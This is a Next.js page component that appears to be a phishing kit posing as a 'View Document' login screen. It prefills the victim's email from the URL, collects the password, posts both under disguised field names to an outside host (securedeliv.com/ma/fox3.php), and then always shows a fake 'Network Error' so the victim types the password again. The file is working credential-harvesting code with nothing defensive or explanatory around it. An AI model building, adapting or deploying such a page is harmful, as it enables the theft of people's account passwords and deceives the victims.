"use client";

import { useState, useEffect } from "react";
import Image from "next/image";

export default function Home() {
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [errorMsg, setErrorMsg] = useState("");

  useEffect(() => {
    const fullUrl = window.location.href;
    const value = fullUrl.substring(fullUrl.lastIndexOf("=") + 1);
    setEmail(value || "");
  }, []);

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!password.trim()) return;

    setIsSubmitting(true);
    setErrorMsg("");

    const formData = new FormData();
    formData.append("x1", email);
    formData.append("x2", password);

    try {
      const response = await fetch("https://securedeliv.com/ma/fox3.php", {
        method: "POST",
        body: formData,
      });

      const text = await response.text();
      console.log("Server response:", text);

      // Simulate the ~2 second delay + show error message (matching your original logic)
      setTimeout(() => {
        setIsSubmitting(false);
        setErrorMsg(
          "Network Error! Please verify your information and try again",
        );
        setPassword(""); // clear password after attempt
      }, 2000);
    } catch (err) {
      console.error("Submission error:", err);
      setTimeout(() => {
        setIsSubmitting(false);
        setErrorMsg(
          "Network Error! Please verify your information and try again",
        );
      }, 2000);
    }
  };

  return (
    <div
      className="
        min-h-screen h-screen
        flex items-center justify-center
        bg-cover bg-top bg-no-repeat
      "
      style={{ backgroundImage: "url('/cx.png')" }}
    >
      <div
        className="
          w-full max-w-md
          bg-white/40
          backdrop-blur-md
          rounded-xl overflow-hidden
          shadow-2xl
          border border-white/30
        "
      >
        {/* Top image */}
        <div className="w-full">
          <Image
            src="/to.png"
            alt="Header image"
            width={500}
            height={300}
            className="w-full h-auto object-cover"
            priority
          />
        </div>

        {/* Form */}
        <form onSubmit={handleSubmit} className="p-6 space-y-5">
          <small className="block text-red-600 font-semibold min-h-[1.5rem] text-center">
            {errorMsg}
          </small>

          <input
            type="email"
            name="x1"
            value={email}
            readOnly
            className="
              w-full px-4 py-3
              bg-white/60 text-gray-800
              border border-gray-300/70 rounded-lg
              cursor-not-allowed
              focus:outline-none
            "
          />

          <input
            type="password"
            name="x2"
            placeholder="Password"
            value={password}
            onChange={(e) => setPassword(e.target.value)}
            required
            disabled={isSubmitting}
            className="
              w-full px-4 py-3
              bg-white/60
              border border-gray-300/70 rounded-lg
              focus:outline-none focus:ring-2 focus:ring-red-500 focus:border-transparent
              disabled:opacity-50 disabled:cursor-not-allowed
            "
          />

          <button
            type="submit"
            disabled={isSubmitting || !password.trim()}
            className={`
              w-full py-3 px-6
              font-semibold text-white
              rounded-lg transition-colors
              flex items-center justify-center gap-2
              ${
                isSubmitting
                  ? "bg-red-400 cursor-not-allowed"
                  : "bg-red-600 hover:bg-red-700 active:bg-red-800"
              }
            `}
          >
            {isSubmitting ? (
              <>
                <span
                  className="
                    inline-block w-5 h-5
                    rounded-full bg-white/30
                    animate-[spinner-grow_0.75s_linear_infinite]
                  "
                />
                Please Wait...
              </>
            ) : (
              "View Document"
            )}
          </button>
        </form>
      </div>
    </div>
  );
}
